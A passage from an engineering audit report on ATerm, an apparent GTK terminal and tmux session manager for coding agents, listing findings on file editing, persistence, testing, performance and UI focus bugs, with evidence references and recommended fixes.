- **Description:** After a restart no project is selected, every group is collapsed, and each project's active tab is forgotten.
- **Recommendation:** Store the selected project, the expanded groups and the active terminal per project in a sidecar file like `window.json` (`aterm/windowstate.py:52`), not in `config.json`. Apply them after reconciliation, and never use them to start anything.
- **Verification:** Lowered to low. The original recommendation to use `config.json` was corrected.

#### UX-06 — The grid does not show which cell has keyboard focus
- **Severity:** low · **Kind:** ux-gap · **Effort:** S · **Scope:** in-spec · **Dimensions:** Agent-workflow UX; UI polish
- **Evidence:** `aterm/grid.py:132-149`; `aterm/workspace.py:70-90`; `aterm/app.py:254-259`
- **Description:** Cells are a plain label above the widget. With several agents tiled, VTE's hollow or filled cursor is the only cue, so typing into the wrong agent is a real risk.
- **Recommendation:** Toggle a style class from the VTE's focus-in/focus-out. Restore focus to the previously focused cell only once the indicator exists. Add a test that the class follows focus.
- **Verification:** Refuted sub-claims: cells do show the detached and ended pages (the moved widget is the whole `TerminalTab` stack), and a stale cell title after a rename cannot be reached from the UI. Zoom-cell and jump-to-tab need approval.

#### UX-07 — Telling terminals apart is hard: default "Terminal N", rename only by double-click and a modal dialog, no terminal-tab menu
- **Severity:** low · **Kind:** ux-gap · **Effort:** S · **Scope:** needs-owner-approval · **Dimensions:** Agent-workflow UX
- **Evidence:** `aterm/app.py:98-105`, `1328`, `673-682`; `aterm/workspace.py:130-156`, `399-425`; `specs/006-tab-menu/spec.md` FR-1
- **Recommendation:** A terminal-tab context menu (Rename…, Close…), inline or F2 rename, and optionally the foreground command (`#{pane_current_command}`) fetched when a tab is revealed, never by polling.
- **Verification:** Grid cells already read "project · terminal" (`workspace.py:84`). The real gap is inside a single project.

#### UX-08 — Per-terminal launch presets are a refused category
- **Severity:** low · **Kind:** feature-proposal · **Effort:** M · **Scope:** needs-owner-approval (MAJOR constitution amendment) · **Dimensions:** Agent-workflow UX
- **Evidence:** spec line 32; `.specify/memory/constitution.md:66-71`, `82-86`, `320-322`; `aterm/tmux.py:66-81`
- **Description:** This is raised so it cannot slip into a plan as a "small feature". Principle I refuses agent launch templates outright.
- **Recommendation:** Either record it as refused, or amend the constitution explicitly. Never re-run a preset on reconnect (principle III).
- **Verification:** The finding's own "command string typed once" variant is itself a launch template. A send-keys input path would need its own invariants.

### 4.4 File browsing, viewer & editing

#### EDIT-01 — The editable viewer has no undo or redo; spec 003 FR-1 is unmet and a code comment claims otherwise
- **Severity:** medium · **Kind:** bug · **Effort:** M · **Scope:** in-spec · **Dimensions:** File viewer & editing
- **Evidence:** `specs/003-file-editing/spec.md:35` (FR-1); `aterm/viewer.py:203-211` (the comment at 208-209), `304-321`; `aterm/gutter.py:3`; `specs/003-file-editing/tasks.md:13` (T004 checked)
- **Description:** GTK 3.24's `TextBuffer`/`TextView` have no undo (introspection was checked on this machine), and GtkSourceView is not installed. Ctrl+Z does nothing. Recovery means "Discard Changes and Reload", which drops every other edit too.
- **Recommendation:** Build a small undo stack from `insert-text`/`delete-range`, grouped by `begin/end-user-action` and cleared on reload, bound to Ctrl+Z, Ctrl+Shift+Z and Ctrl+Y. Fix the comment, and record the gap in the verification report.
- **Verification:** Lowered from high: nothing reaches disk without an explicit save. The verification report never claimed undo works.

#### EDIT-02 — Opening a FIFO, a device symlink or a very large file can block the shared workers or exhaust memory
- **Severity:** medium · **Kind:** bug · **Effort:** S · **Scope:** in-spec · **Dimensions:** File viewer; Security; Performance; Session lifecycle
- **Evidence:** `specs/001-aterm-mvp/contracts/file-monitoring.md:31` ("validate it is a regular readable file"); `aterm/viewer.py:53-67`, `213-217`, `442-449`, `515-517`; `aterm/files.py:52-55`, `181-188`, `226-231`; `aterm/app.py:117-126`, `870-879`, `889-895`; `aterm/tmux.py:400-411`; spec §7.1 line 246; constitution lines 202-215
- **Description:** `read_text_file` calls `open().read()` with no `S_ISREG` check, size cap or `O_NONBLOCK`. The tree lists FIFOs and devices as files and follows symlinks when opening. A FIFO blocks the worker in `open()`; this was reproduced, and `timeout 3` exited with 124. A committed `x -> /dev/zero` reads without end (inferred). Two such files starve all tmux work (SESS-03). A multi-GB log is read in full and then `set_text` runs on the GTK thread.
- **Recommendation:** Open with `O_NONBLOCK`, `fstat`, and refuse anything that is not a regular file. Read at most cap+1 bytes and show "file too large" beyond that. Apply the same cap on reload. Use a separate file-I/O executor. Add `mkfifo` and `/dev/zero` fixtures.
- **Verification:** Medium after three passes; one kept it high. Reloads run on GIO's own threads, not the shared pool.

#### EDIT-03 — Filling the file tree is quadratic on the GTK thread
- **Severity:** medium · **Kind:** bug · **Effort:** S–M · **Scope:** in-spec · **Dimensions:** File viewer; Performance
- **Evidence:** `aterm/files.py:111-127`, `130-196`, `197-208`, `242-268`; spec §9 line 310; F3 (line 393)
- **Description:** `_apply_scan` appends every entry to the live `TreeStore` in one idle callback, and `GtkTreeStore.append` walks the siblings. Independent measurements under Xvfb: 10k entries took about 1.7–3.2 s and 20k took about 6–15 s, freezing every terminal. The scan repeats on every expansion.
- **Recommendation:** Build a detached model, or prepend in reverse; measured at about 0.5–0.8 s for 10k. Add rows in idle batches with the generation and token check between batches. Cap rows with an "N more (show all)" row. Add a timing test.
- **Verification:** `_find_iter` is linear and minor (0.084 s for a 10k miss). Not a §7.1 violation; this is responsiveness. Sessions keep running during the freeze. `.git/objects` was a poor example.

#### EDIT-04 — Save replaces the inode without checking write permission, ownership or hard links
- **Severity:** medium · **Kind:** bug/risk · **Effort:** M · **Scope:** in-spec · **Dimensions:** File viewer; Security
- **Evidence:** `aterm/viewer.py:79-89`, `170`, `360-364`, `383-387`; `aterm/atomicfile.py:32-64`; `aterm/filepaths.py:73` with `aterm/app.py:1131`, `1237`; `.specify/memory/constitution.md:180-182`, `188-189`
- **Description:** Viewers are editable whenever the content decoded. Using ATerm's own `write_atomic`: a 0444 file was overwritten and stayed 0444, and saving one of two hard-linked names left the other with the old content (nlink dropped to 1). File Info says "Editable: yes". Ownership, ACLs and xattrs are lost with the inode (inferred). When the directory is not writable, the error names the file instead of the directory.
- **Recommendation:** Record `os.access(W_OK)` and `st_nlink` at open. Show read-only files as read-only, or confirm before overwriting them. Confirm or refuse when nlink > 1. Try `chown` to the original owner where permitted. Name the directory in errors. Add tests.
- **Verification:** The suggested in-place truncate-and-write fallback conflicts with principle IV's atomic replace. Use refuse/confirm, or ask the owner to amend the principle.

#### EDIT-05 — The menu disables "Save As…" for a deleted file, while the save error tells the user to use Save As
- **Severity:** medium · **Kind:** ux-gap · **Effort:** S · **Scope:** in-spec · **Dimensions:** File viewer
- **Evidence:** `aterm/tabmenu.py:63` (`enabled=editable and exists`); `aterm/app.py:951-953`, `1133`, `1257-1271`; `aterm/viewer.py:193`, `289`, `310-315`, `343-348`, `~437`; `specs/006-tab-menu/spec.md` FR-4; `tests/unit/test_tabmenu.py:118-122`
- **Description:** When an agent or `git clean` deletes a file with unsaved edits, the recommended recovery is greyed out. Save stays enabled and fails again, and only Ctrl+Shift+S (unmentioned anywhere) works.
- **Recommendation:** Drop `and exists` from SAVE_AS. Make the status actionable. Add a test for a deleted file with unsaved edits.
- **Verification:** The claim that the quit flow leads the user to Discard is a guess about behaviour; Cancel, Copy All Text and Ctrl+Shift+S all exist.

#### EDIT-06 — Refreshing the file tree collapses everything and loses position
- **Severity:** medium · **Kind:** ux-gap · **Effort:** M · **Scope:** in-spec · **Dimensions:** File viewer
- **Evidence:** `aterm/app.py:275`, `281-286`, `1809`; `aterm/files.py:102-109`, `166-176`; spec §7.1 line 244
- **Description:** Refresh is the only way to see files an agent created, and it re-roots the tree, losing expansion, selection and scroll. Switching projects does the same.
- **Recommendation:** Remember expanded paths and the selection per project, in memory, and re-expand only directories the user already opened.
- **Verification:** Subfolders collapsing on re-expand is mostly GTK's own behaviour, not this code. "Most frequent friction point" is unsupported; medium is the upper bound.

#### EDIT-07 — Symlinks are handled inconsistently, and Save As forces mode 0644
- **Severity:** low · **Kind:** bug · **Effort:** S · **Scope:** in-spec · **Dimensions:** File viewer; Persistence; Security; Completeness critic
- **Evidence:** `aterm/viewer.py:85`, `361-364`, `380-387`; `aterm/app.py:963-967`, `1227-1239`; `aterm/config.py:253-264`, `299`; `aterm/sets.py:116`; `aterm/atomicfile.py:56-57`; `aterm/dialogs.py:285`; `docs/audit-2026-11-30.md` defect 3; `CHANGELOG.md:36-37`; `tests/unit/test_viewer_edit.py:185`
- **Description:**
  - The fix for defect 3 went into `save()` only. Save As over an existing symlink (after the overwrite prompt) replaces the link.
  - `save_config` and set writes replace a symlinked `config.json`. A probe confirmed it: a stow- or chezmoi-managed link became a regular file.
  - Save As to a new path forces 0644 through `chmod`, ignoring the umask; `save()` falls back to 0600.
  - `save()` follows links outside the project with no visible marker; File Info is the only hint.
- **Recommendation:** Resolve the write target in one place, ideally `write_atomic`. Read the umask once at startup, before threads start, and use `0o666 & ~umask`. Show a "symlink → target" marker. Add tests.
- **Verification:** The stat-escape in Save As is only a narrow race (TOCTOU). Writing through links on an explicit save matches mainstream editors and is not a defect; a warning for targets outside the project needs owner sign-off.

#### EDIT-08 — The reset-on-every-event debounce can starve updates, and a reload drops the selection
- **Severity:** low · **Kind:** risk · **Effort:** S · **Scope:** in-spec · **Dimensions:** File viewer
- **Evidence:** `aterm/viewer.py:22`, `128-150`, `435-438`, `470-475`, `487-493`, `512-527`; `specs/001-aterm-mvp/contracts/file-monitoring.md:58-61`; `tests/unit/test_monitor.py:79`, `89`
- **Recommendation:** Add a maximum wait (for example 500 ms after the first event). Restore cursor and selection, clamped to the new length. Add a test with a continuous stream of events.
- **Verification:** Not reproduced. Starvation depends on how the writer writes: open-append-close loops can starve it, while long-lived appenders are rate-limited by GIO.

#### EDIT-09 — The line-number gutter is a separate TextView and can drift out of alignment
- **Severity:** low · **Kind:** risk · **Effort:** M · **Scope:** in-spec · **Dimensions:** File viewer
- **Evidence:** `aterm/gutter.py:3-7`, `27-42`, `53-56`; `aterm/viewer.py:206-207`, `262-279`; `specs/006-tab-menu/spec.md:45-46` (FR-9)
- **Recommendation:** Draw numbers in the main view's LEFT border window, for visible lines only. This also fixes PERF-01.
- **Verification:** Not reproduced. Emoji and CJK fallback fonts are the credible triggers; box-drawing characters were overstated.

#### EDIT-10 — Data-safety edge cases are untested
- **Severity:** low · **Kind:** test-gap · **Effort:** S · **Scope:** in-spec · **Dimensions:** File viewer
- **Evidence:** `tests/unit/test_viewer_edit.py:38-200`; `tests/unit/test_monitor.py:31-152`; `tests/unit/test_files.py:66-178`; `tests/unit/test_atomicfile.py:8-40`
- **Description:** No test covers FIFOs, 0444 files, hard links, Save As onto a link, size caps, large directories or undo. Only a read-only directory is tested (`test_atomicfile.py:29-40`).
- **Recommendation:** Add focused tests as each fix in EDIT-01/02/03/04/07 lands.

#### EDIT-11 — Proposal: find in file, go to line, and a Ln/Col readout
- **Severity:** low · **Kind:** feature-proposal · **Effort:** M · **Scope:** needs-owner-approval · **Dimensions:** File viewer
- **Evidence:** `aterm/viewer.py:205`, `230-236`, `304-321`; `specs/003-file-editing/spec.md:59`; spec §1.2 line 32; constitution line 70
- **Recommendation:** A small spec: a `Gtk.SearchBar` with forward search and no replace, plus Ctrl+G. Make it work in read-only viewers too; today's key handler returns early for them and the toolbar is not shown.

#### EDIT-12 — Proposal: conflict resolution beyond Overwrite or Reload
- **Severity:** low · **Kind:** feature-proposal · **Effort:** M · **Scope:** needs-owner-approval (a copy-only fix is in-spec) · **Dimensions:** File viewer
- **Evidence:** `aterm/dialogs.py:145-155`, `197-215`; `aterm/app.py:935-973`; `aterm/viewer.py:372-394`; `specs/003-file-editing/spec.md:24`, `43` (FR-5)
- **Recommendation:** In-spec: mention "Cancel, then Save As…" in the conflict text, since that already keeps both versions. With approval: a read-only `difflib` diff in the dialog.
- **Verification:** "One side is always lost" is false.

### 4.5 Persistence, config, saved sets & window state

#### PERS-01 — Loading a saved set discards unsaved file edits without asking
- **Severity:** high · **Kind:** bug · **Effort:** S · **Scope:** in-spec · **Dimensions:** Persistence
- **Evidence:** `aterm/app.py:298-330` (`workspace.reset()` at about 319-321), `359-369` (the dialog says "project files are not touched"), `1257-1271` (`_confirm_dirty_viewers`, called only at `:653`, `:1061`, `:1274`), `1710`, `1738`; `aterm/workspace.py:296-317`; `specs/003-file-editing/spec.md` FR-4 and table row (line 25); `docs/audit-2026-11-30.md` defect 1; `tests/unit/test_saved_sets_app.py:70-158`
- **Description:** Project removal, bulk quit and window close all prompt for unsaved viewers; Load Set does not. `reset()` destroys every viewer in every project with no dirty check. This is the same defect class the earlier audit fixed only for bulk quit.
- **Recommendation:** Call `if not self._confirm_dirty_viewers(): return False` after the `_creating`/`_closing` guard and before `save_config`, so Cancel leaves both the config and the UI untouched. Add tests: a dirty viewer in a project that is not selected, Cancel, and a failed Save.
- **Verification:** Confirmed by all three skeptics. The constitution's "never discard" rule concerns external changes; the governing text is 003 FR-4 and the "silent discard" row.

#### PERS-02 — Loading a set leaves the current layout's live sessions, including running agents, with no tab, no warning and a restore point only one save deep
- **Severity:** medium · **Kind:** risk · **Effort:** S (warning) to M (`.bak` policy) · **Scope:** in-spec for the warning, save-first offer, `.bak` policy and socket hint; **needs-owner-approval** for an "unmanaged sessions" view · **Dimensions:** Architecture; Session lifecycle; Persistence; Competitive
- **Evidence:** `aterm/app.py:298-330`, `359-369`, `486-509`, `998-1004`; `aterm/tmux.py:41-52`, `272-291`, `373-391`; `aterm/config.py:253-264`, `294`; `specs/002-saved-sets/spec.md:68-69` (FR-3, FR-4, FR-5, "Replace" decision)
- **Description:** A set load rewrites `config.json`. Reconciliation maps only config to tmux, even though `discover_sessions` returns every session. Terminals that are not in the target set keep running, possibly editing files, and nothing in the UI points to them. The dialog says sessions "are not touched" but does not say they will disappear. `config.json.bak` holds the old layout only until the next metadata save.
- **Recommendation:**
  - Name the live terminals that will drop out (as the bulk-close dialog does) and offer "Save current layout first".
  - Refresh `.bak` before a set load, or once per process, rather than on every save.
  - Put the socket path in the "no server" ended message (see CRIT-07).
  - With approval, add a view that lists sessions on the aterm server with no config entry and offers Adopt or End.
- **Verification:** Replacing the layout is the designed behaviour. Re-loading a saved set that contains those terminals reattaches them (spec 002 row 69), so the loss is permanent only for a layout never saved as a set. Several passes lowered it from high to medium. Session names are opaque IDs, so `tmux -L aterm ls` is a poor recovery path.

#### PERS-03 — An invalid config makes ATerm unusable, with no recovery guidance
- **Severity:** low · **Kind:** ux-gap · **Effort:** S · **Scope:** in-spec (a "Restore" button needs owner approval) · **Dimensions:** Persistence
- **Evidence:** `aterm/app.py:142-151`; `aterm/config.py:253-264`, `281-286`; `README.md:38-39`
- **Recommendation:** Validate the backup at startup and name it in the dialog. Document the manual recovery in the README.
- **Already tracked:** `docs/backlog-plan.md:11` (P0-1 promised to "document manual recovery"; the backup shipped, the documentation did not).
- **Verification:** `.bak` is the state before the last change, not the "last valid" state. ATerm cannot itself write an invalid config.

#### PERS-04 — A non-UTF-8 set file escapes `list_sets` and breaks Save Session (violates 002 FR-7)
- **Severity:** low · **Kind:** bug · **Effort:** S · **Scope:** in-spec · **Dimensions:** Persistence
- **Evidence:** `aterm/sets.py:64-85`, `129-132`, `145-147`; `aterm/app.py:290-296`, `341-347`, `1722-1727`; `specs/002-saved-sets/spec.md:45-46`; `tests/unit/test_sets.py:72-81`
- **Description:** Reproduced in a scratch directory. One bad file makes saving any set fail silently (a traceback on stderr only), and it empties the Load and Delete menus.
- **Recommendation:** Read bytes and decode explicitly, mapping `UnicodeDecodeError` to `SetError`.
- **Verification:** `config.load_config` handles decode errors but not `RecursionError` either.

#### PERS-05 — Each metadata change runs four fsyncs and a re-read synchronously on the GTK thread
- **Severity:** low · **Kind:** risk · **Effort:** S–M · **Scope:** in-spec · **Dimensions:** Persistence; Performance
- **Evidence:** `aterm/config.py:252-264`, `267-301`; `aterm/atomicfile.py:52-58`; `aterm/app.py:222`, `316`, `696-698`, `1107`, `1333-1340`, `1395`, `1641-1649`; `aterm/viewer.py:364`; `aterm/windowstate.py:108-115`; `docs/verification-report.md:88-92`; spec §9
- **Recommendation:** Measure the cost and record it in the verification report. Use `os.link` rotation for the backup, or refresh it less often, which also helps PERS-02 (but that changes the documented per-save `.bak`; update P0-1 and the CHANGELOG). Drop the fsync from the geometry write. Keep the config write synchronous, or chain session creation on a single-writer future so persist-before-create (P2-3, 9f9ed76) still holds.
- **Verification:** The latency is unmeasured. Writing on the GTK thread is a deliberate P2-3 trade-off.

#### PERS-06 — The menus call saved sets "Session", which suggests restoring tmux processes
- **Severity:** low · **Kind:** ux-gap · **Effort:** S · **Scope:** in-spec (confirm the noun with the owner) · **Dimensions:** Persistence
- **Evidence:** `aterm/app.py:1707`, `1710`, `1715`, `1730` versus `336-375` ("set") and `1758`, `1760` (where "sessions" means tmux); `README.md:116`; `docs/verification-report.md:219`; `tests/unit/test_session_exit.py:75`
- **Verification:** The label was the owner's own choice (a2bd3db).

### 4.6 Testing, CI & verification

Test run during the audit: `python3 -m pytest -q` gave **397 passed, 0 failed, 0 skipped, 7 warnings in about 25 s**. GDK fell back to the owner's live Wayland session (`wayland-0`) even with `DISPLAY` and `WAYLAND_DISPLAY` unset. CI runs on Xvfb (X11) and is green.

#### QA-01 — No automated test runs against a real tmux, although CI installs it
- **Severity:** medium · **Kind:** test-gap · **Effort:** M · **Scope:** in-spec · **Dimensions:** Session lifecycle; Testing
- **Evidence:** `.github/workflows/tests.yml:16-25`, `48-57`; `tests/unit/test_tmux.py:37-370`; `tests/unit/test_create_flow.py:153-174`; `tests/unit/test_creation_thread.py:41`, `76-82`; `tests/unit/test_reconnect.py`; `aterm/tmux.py:100-113`, `207-220`, `223-243`, `272-291`; `tests/acceptance/results.md:46-52`
- **Description:** Exact `=` targeting, the absent-versus-stale socket messages (English stderr matching), `;`-chained `set-option`, `pane_dead` and survival after a SIGKILLed client are tested only as argv equality or with fakes. Example: dropping `=` from `kill_session_argv` and updating the expected list keeps CI green.
- **Recommendation:** Add a live-tmux module with a per-test `TMUX_TMPDIR`. Cover create/has; the `t_1` versus `t_10` prefix collision; safety options and the new SESS-01 options read back; a SIGKILLed client; discovery parsing of a dead pane; and kill leaving sibling sessions alone. Clean up with `kill-server` on that private socket. Under CI, treat a missing tmux as a failure, not a skip.
- **Verification:** Lowered from high to medium. The real behaviour was verified manually (C1–C7). The smoke test does run `tmux -V` and an absent-server `list-sessions`.

#### QA-02 — The session-lifetime acceptance evidence predates the code it covers and is not pinned to a revision
- **Severity:** medium · **Kind:** risk · **Effort:** S · **Scope:** in-spec · **Dimensions:** Testing
- **Evidence:** `tests/acceptance/results.md:3`, `46-52` (C rows), `105` (F1), `148` (only `eb28825` is pinned); commits 9f9ed76, a2bd3db, 1d4c894, f7efb7b; `docs/verification-report.md:3`, `34`, `37`, `258`, `305-308`
- **Recommendation:** Record HEAD, display server and version on each row. Re-run F1, C1 and C2 on HEAD. Automate F1 and C2 (see QA-03).
- **Already tracked:** `docs/backlog-plan.md:23` (P1-5 "Pin evidence to a revision"), still open; the Status section at `61-81` does not mark it done.
- **Verification:** Lowered to medium. No regression has been observed, and the new creation ordering has unit tests.

#### QA-03 — The launch smoke test cannot tell a healthy start from a stall
- **Severity:** medium · **Kind:** test-gap · **Effort:** S · **Scope:** in-spec · **Dimensions:** Testing
- **Evidence:** `.github/workflows/tests.yml:59-81`; `tests/acceptance/gui_launcher.py:3-7`, `28-32`; `aterm/app.py:139-160`, `433-483`, `1844`
- **Description:** It passes on exit code 124 plus an empty log, with an empty config. The project's own launcher documents a pre-activation stall on Xvfb. Error dialogs are not logged, so they pass too. The test never exercises reconciliation, safety, a VTE spawn or attach.
- **Recommendation:** Seed one project and terminal and pre-create its session. Assert that a window exists and that `tmux -L aterm list-clients` shows a client. Then `kill -9` the GUI and assert the session survives. Launch through `gui_launcher.py` if the stall applies, and install `xdotool`/`x11-utils`.

#### QA-04 — CI never runs on Wayland, and local runs silently use the live Wayland desktop
- **Severity:** low · **Kind:** test-gap · **Effort:** M · **Scope:** in-spec · **Dimensions:** Testing
- **Evidence:** `.github/workflows/tests.yml:30-34`, `62-73`; commit 07a0ec0; `tests/unit/test_windowstate.py:89-103`; `aterm/app.py:169-196`; `docs/verification-report.md:8-19`
- **Recommendation:** Add a headless-weston job, and a `pytest_report_header` that prints the GDK backend.
- **Verification:** The only backend-specific code is the positioning probe. The working-tree `CLAUDE.md` (uncommitted) already removed "display-free".

#### QA-05 — Clipboard tests use only a fake VTE
- **Severity:** low · **Kind:** test-gap · **Effort:** S · **Scope:** in-spec · **Dimensions:** Testing
- **Evidence:** `tests/unit/test_clipboard.py:23-187`; `aterm/terminal.py:345-349`, `412-415`; `tests/unit/test_terminal_states.py:131-138`; `tests/acceptance/automated_gui.md:1-6`
- **Recommendation:** Add a display-gated test with a real `Vte.Terminal` and synthesized key events.
- **Verification:** The latest D run is pinned (`results.md:144-148`).

#### QA-06 — Tests are not isolated from the real `~/.config/aterm`, and display gating is copy-pasted and leaky
- **Severity:** low · **Kind:** risk · **Effort:** S · **Scope:** in-spec · **Dimensions:** Testing
- **Evidence:** `aterm/app.py:115`, `1666-1667`; `tests/unit/test_app_shell.py:29-177`; `tests/unit/test_reconnect.py:71`; no `conftest.py`; `_display_available` duplicated in 25 files; early `return` at `tests/unit/test_windowstate.py:71-72`, `97-98` and `tests/unit/test_icons.py:35-36`
- **Recommendation:** An autouse conftest fixture that sets `XDG_CONFIG_HOME` and `TMUX_TMPDIR` to `tmp_path` and fails on the real path. A shared `needs_display` marker. Turn the early returns into skips.
- **Verification:** A suite run with scratch variables wrote no config, so the risk is latent.

#### QA-07 — The verification documents contradict each other and the stored evidence is incomplete
- **Severity:** low · **Kind:** risk · **Effort:** S · **Scope:** in-spec · **Dimensions:** Testing
- **Evidence:** `docs/verification-report.md:9`, `14`, `35-37`, `66`, `180`, `296-298` (tool names lost: "with  (uinput) and ,"), `308`; `tests/acceptance/results.md:8`, `99`, `107`, `127`, `136`, `139`, `144-160`; `tests/acceptance/README.md:11-13`; `tests/acceptance/evidence/`; `docs/backlog-plan.md:20`, `70`
- **Recommendation:** Rewrite the summary and the verified/assumed sections from the row tables. Restore "ydotool" and "wl-clipboard". Drop the hard-coded counts (326/300 versus 397 actual). Store artefacts for the D and E9 rows.

#### QA-08 — No lint or static check in CI
- **Severity:** low · **Kind:** tech-debt · **Effort:** S · **Scope:** in-spec · **Dimensions:** Testing
- **Evidence:** `.github/workflows/tests.yml`; unused imports at `aterm/config.py:12`, `aterm/sets.py:17`, `aterm/viewer.py:12`, `tests/unit/test_tabmenu.py:1`, `tests/unit/test_windowstate.py:3`; 58 `# noqa` markers
- **Recommendation:** Use apt's `python3-flake8`, which honours `noqa`; pyflakes does not, and it would flag the intentional probes at `aterm/deps.py:87`, `95`.
- **Verification:** The "undefined names" risk is hypothetical; none was found.

#### QA-09 — GLib criticals pass silently
- **Severity:** low · **Kind:** test-gap · **Effort:** S · **Scope:** in-spec · **Dimensions:** Testing
- **Evidence:** criticals at `aterm/terminal.py:472` during `tests/unit/test_terminal_states.py:131-138`; `aterm/terminal.py:435-472`
- **Recommendation:** Find out whether the critical comes from the unspawned-VTE test setup or from the production close path, then run CI with `G_DEBUG=fatal-criticals`.
- **Verification:** ATerm disconnects its handlers before destroying, so the suggested root cause was wrong.

#### QA-10 — Monitor and app tests wait fixed times instead of waiting for a condition
- **Severity:** low · **Kind:** test-gap · **Effort:** S · **Scope:** in-spec · **Dimensions:** Testing
- **Evidence:** `tests/unit/test_monitor.py:25-28`, `99-149`; `tests/unit/test_app_shell.py:142-152`; `tests/unit/test_navigator_grid.py:61-71`; `docs/verification-report.md:14-17`
- **Recommendation:** A `wait_until` helper. Sentinel events for the negative cases. An explicit message for inotify ENOSPC.
- **Verification:** The "closing" test passes because teardown works; its weakness is that it cannot fail.

### 4.7 Performance, responsiveness & resource use

Measurements were taken under Xvfb with software rendering. The scaling is reliable; absolute numbers will differ on a real desktop.

#### PERF-01 — Each keystroke does work proportional to the whole file; with line numbers on, large files lag badly
- **Severity:** medium · **Kind:** bug · **Effort:** S · **Scope:** in-spec · **Dimensions:** Performance; File viewer
- **Evidence:** `aterm/gutter.py:19-24`, `43`, `47-51`; `aterm/viewer.py:245-249`, `278-279`, `284-296`; `aterm/app.py:1203`; `specs/006-tab-menu/spec.md:45-46`
- **Description:** On every `changed` signal the gutter rebuilds and `set_text`s every number, and the dirty check copies the whole buffer. Measured per keystroke: 20k lines, about 3.3 ms without the gutter and 52–94 ms with it; 200k lines, 21–28 ms without and 610–663 ms with. One pass, including relayout, measured about 2 s at 20k. Turning the gutter off does not disconnect it (48–62 ms remain).
- **Recommendation:** Cache the line count and do nothing when it is unchanged or the gutter is hidden. Use the buffer's modified flag for dirtiness. Add a test with a time budget (but see PERF-06).
- **Verification:** Medium after three passes (one high). The File-viewer pass rated it low, because line numbers are off by default.

#### PERF-02 — A growing monitored file re-reads and replaces the whole buffer on the GTK thread, and opening a file has no size cap
- **Severity:** medium · **Kind:** risk · **Effort:** M · **Scope:** in-spec (the threshold behaviour is a small owner UX call) · **Dimensions:** Performance
- **Evidence:** `aterm/viewer.py:22`, `55-67`, `128-150`, `168-170`, `213-217`, `442-497`, `512-527`; `aterm/app.py:874-891`; spec §9 (lines 310-312); constitution lines 202-215
- **Description:** Each reload compares, decodes and `set_text`s the whole file on the main thread. Measured: about 0.36–0.46 s per cycle for 14–16 MiB headless, so a log written every few hundred ms keeps the UI mostly frozen. Content is held three times.
- **Recommendation:** An append fast path when the new bytes start with the old content. A leading-edge or maximum-wait rate limit. A size threshold (read-only or refuse). Keep one saved copy.
- **Verification:** The reads themselves run off the GTK thread. Writes closer together than 120 ms starve the debounce (stale view) rather than freezing it. Lowered from high.

#### PERF-03 — Grid reflow unrealizes and re-realizes every terminal on every size allocation, and drops keyboard focus
- **Severity:** medium · **Kind:** bug · **Effort:** S · **Scope:** in-spec · **Dimensions:** Performance
- **Evidence:** `aterm/grid.py:39-46`, `112`, `117-129`, `144-147`, `155-182`; `aterm/workspace.py:165-166`
- **Description:** `reflow` removes and re-attaches every cell even when the shape is unchanged. In a probe, 30 resize steps caused 29–30 reflows and 116–120 unrealize/realize events. After one resize, `win.get_focus()` was `None`, so the focused agent loses focus.
- **Recommendation:** Return early when the shape and cells are unchanged. When they do change, update child properties without removing widgets, from idle. Add a test asserting zero unrealize events and preserved focus.
- **Verification:** The link to the E9 blank-terminal report was refuted (E9 is recorded as PASS).

#### PERF-04 — Every live terminal in every project is attached at startup and stays attached
- **Severity:** low · **Kind:** risk · **Effort:** M · **Scope:** in-spec (spec §5.3 line 178 allows detach and reattach) · **Dimensions:** Performance; Session lifecycle
- **Evidence:** `aterm/app.py:486-509`, `1406-1430`; `aterm/terminal.py:336-350`, `368-391`; `aterm/workspace.py:202-222`; `docs/verification-report.md:253-265`; `CHANGELOG.md:41-43`
- **Recommendation:** Attach when a project or grid is first shown. Then measure at N≈40–60 terminals.
- **Verification:** The "~8 MiB per terminal" figure is an unsupported extrapolation from one 12-terminal total (100.9 MiB). Lazy attach must also cover the grid. The "activity cue" it was said to affect does not exist.

#### PERF-05 — The directory monitor calls `realpath` for every sibling event, once per open viewer
- **Severity:** low · **Kind:** tech-debt · **Effort:** S · **Scope:** in-spec · **Dimensions:** Performance
- **Evidence:** `aterm/viewer.py:96-128`, `166`, `407-440`
- **Recommendation:** Compare `file.get_path()` with the cached `_watch_path` directly.
- **Verification:** Close to a nit; GIO rate-limits change events.

#### PERF-06 — No test catches a performance or scale regression
- **Severity:** low · **Kind:** test-gap · **Effort:** S · **Scope:** in-spec · **Dimensions:** Performance
- **Evidence:** `tests/unit/test_grid.py:93-110`; `tests/unit/test_terminal_states.py:131-136`; `docs/verification-report.md:253-265`; F3
- **Recommendation:** Start with structural tests that cannot flake: zero unrealize events across same-shape reflows, and large work done off the main thread. Timing budgets conflict with the owner's recorded rejection of a "benchmark suite" (`docs/backlog-plan.md:38`, P3-1), so they need that decision revisited.

### 4.8 UI polish, keyboard-first, accessibility & HIG

#### UI-01 — Arrow-key navigation in the project tree moves focus into a live terminal; the next keys drive the agent
- **Severity:** high · **Kind:** bug · **Effort:** S · **Scope:** in-spec (needs a one-line contract amendment) · **Dimensions:** UI polish
- **Evidence:** `aterm/navigator.py:81-84`, `167-180`; `aterm/app.py:261-279`; `aterm/workspace.py:202-221`; `aterm/terminal.py:427-433`; `tests/unit/test_switching.py:76-88`; `specs/001-aterm-mvp/contracts/terminal-interaction.md:21`, `107`; `specs/001-aterm-mvp/tasks.md:108`, `159`
- **Description:** In SINGLE selection mode, Up/Down changes the selection. `_on_selection_changed` then calls `show_project`, which `grab_focus()`es the current tab's VTE. After one arrow press, Down/Up/Enter go to the program. With Claude Code at a 1/2/3 permission prompt, "Down, Enter" picks option 2. The tree's type-ahead search triggers the same path.
- **Recommendation:** Grab terminal focus only on a pointer click or `row-activated`, and keep focus in the tree during keyboard cursor movement. Amend the contract lines that say "focus the active terminal on switch". Update `test_switching` and add a test that keyboard selection keeps focus.
- **Verification:** Two skeptics confirmed it as high. One rated it medium: the trigger needs keyboard browsing plus an agent at a prompt, and nothing is lost without a further key. The GTK move-cursor ordering is reasoned from GTK 3 source and should be confirmed by a display-backed test. The Claude Code scenario is plausible, not observed.

#### UI-02 — The copy keys clash with GNOME Terminal habits, and a stale selection can stop Ctrl+C from interrupting
- **Severity:** medium · **Kind:** risk · **Effort:** S · **Scope:** in-spec (amend contract item 6 and research D6) · **Dimensions:** UI polish
- **Evidence:** `aterm/terminal.py:40-48`, `83-88`; `tests/unit/test_clipboard.py:41`; `specs/001-aterm-mvp/contracts/terminal-interaction.md:104`; `specs/001-aterm-mvp/research.md:324` (D6); spec §6 (about line 230)
